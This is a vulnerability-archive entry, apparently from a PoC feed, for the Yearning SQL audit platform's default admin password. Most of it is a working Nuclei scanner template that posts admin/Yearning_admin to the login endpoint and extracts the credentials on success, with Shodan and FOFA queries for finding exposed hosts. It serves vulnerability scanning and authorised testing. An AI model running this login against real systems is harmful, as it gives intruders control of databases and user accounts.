---
title: 'yearning-default-login: Yearning - Default Login'
cve: ''
severity: 高危
type: ''
vendor: yearning
product: yearning
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/yearning/yearning-default-login.yaml
biupoc_url: https://poc.biu.life/ti/aLGd4VrMQs3Vuu7sgr4BiG45elg9RsPEWOK566zfZD4nIp3UtS1wm3KlfkZ25rSLxfMOx1ouI_IL0Dne
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/yearning/yearning-default-login.yaml
---

# yearning-default-login: Yearning - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aLGd4VrMQs3Vuu7sgr4BiG45elg9RsPEWOK566zfZD4nIp3UtS1wm3KlfkZ25rSLxfMOx1ouI_IL0Dne) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yearning
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Yearning creates the super administrator account admin with the default password Yearning_admin during installation, and the password remains valid until it is changed. An attacker who logs in with these credentials gains full control over the SQL audit platform, including all registered database connections, query and change workflows and user accounts.

## PoC

```yaml
id: yearning-default-login

info:
  name: Yearning - Default Login
  author: s4e-io
  severity: high
  description: |
    Yearning creates the super administrator account admin with the default password Yearning_admin during installation, and the password remains valid until it is changed. An attacker who logs in with these credentials gains full control over the SQL audit platform, including all registered database connections, query and change workflows and user accounts.
  reference:
    - https://next.yearning.io/usage/ixah25xr/
    - https://github.com/cookieY/Yearning/blob/v3.1.9.1/src/service/migrate.go
    - https://github.com/cookieY/Yearning/blob/v3.1.9.1/src/handler/login/login.go
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:yearning:yearning:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    vendor: yearning
    product: yearning
    shodan-query: http.title:"Yearning"
    fofa-query: title="Yearning"
  tags: yearning,default-login,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<title>Yearning</title>")'
        condition: and
        internal: true

  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - Yearning_admin

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"code\":1200", "\"token\":\"", "\"user\":\"admin\"")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 490a0046304402204a1da396a2d996ed862b5c0db1a132a93e222ef24c88e66c7d2e9e845a5d3fae022001aeb3bf2504c792ed0c3fdffebc6d90705a6237358e36c797aafdded5c64824:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_yearning-default-login-yearning-default-login.yaml`](../../pocs/2026/2026_yearning-default-login-yearning-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/yearning/yearning-default-login.yaml
